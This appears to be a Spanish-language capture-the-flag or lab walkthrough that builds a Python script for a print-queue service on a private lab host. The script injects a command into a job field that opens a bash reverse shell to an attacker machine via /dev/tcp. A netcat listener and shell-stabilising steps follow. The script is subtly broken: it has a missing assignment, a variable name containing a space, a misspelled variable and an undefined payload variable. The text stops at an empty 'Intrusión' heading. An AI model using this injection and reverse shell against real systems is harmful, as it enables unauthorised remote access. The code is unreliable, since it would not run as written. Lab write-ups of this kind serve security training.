## Comenzamos a armar el script para conectarnos al servidor

### Identificación
el código que nos dieron nos da pistas acerca de como debemos entrar al servidor

```python
import socket
import select 

HOST = "10.129.248.117"
PORT = 1515
QUEUE "archive_intake"

mensaje malicioso = """'; bash -c 'bash -i >& /dev/tcp/10.10.17.106/4444 0>&1' ;'"""

def receive_available(sock, timeout=2):
    received = b""

    while True:
        readable,_,_ = select.select([sock],[],[],timeout)
        if not redeable:
            break

        chunk = sock.recv(1024)

        if not chunk:
            print ("[DEBUG] El servidor cerró la conexión ")
            break
        
        received += chunk
        print("[DEBUG] Recibido:", repr(chunk))
        print("[DEBUG] HEX:", chunk.hex())
    
    return received

# 2. Enviar un trabajo (Comando 2)
with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    print("# Inicializando impresión")

    s.connect((HOST, PORT))

    # 1. Solicitar acceso a la cola
    s.sendall(b"\x02" + QUEUE.encode() + b"\n")

    ack = s.recv(1)
    print("[DEBUG] ACK inicial:", repr(ack))

    if ack != b"\x00":
        print("Cola rechazada")
        exit()

    # 2. Construir contenido del trabajo
    payload = b"J" + mensaje_malicioso_bytes + b"\n"

    # 3. Enviar header del archivo
    header = f"\x02{len(payload)} cfA001localhost\n".encode()

    s.sendall(header)

    ack = s.recv(1)
    print("[DEBUG] ACK header:", repr(ack))

    if ack != b"\x00":
        print("Header rechazado")
        exit()

    # 4. Enviar contenido
    s.sendall(payload)

    # 5. Leer respuestas
    responses = receive_available(s, timeout=3)

    print("[DEBUG] Respuestas:", repr(responses))
    print("[DEBUG] HEX:", responses.hex())
```

Luego de comprobar que se acepta la conexión, el encabezado y la inyección de comandos procedo a lanzar la reverse shell.

```sh
# mi maquina
nc -nvlp 4444

# mi maquina | otra terminal
python3 script.py
```

### Tratamiento de la TTY

```sh
script /dev/null -c bash
ctrl + z
stty raw -echo; fg

reset xterm
```

### Resize de la terminal
```sh
# mi maquina
stty size

# maquina vulnerada
stty rows 54 columns 238
```

### Seteo de TERM

```sh
# permite ctrl + L
export TERM=xterm

```

## Intrusión

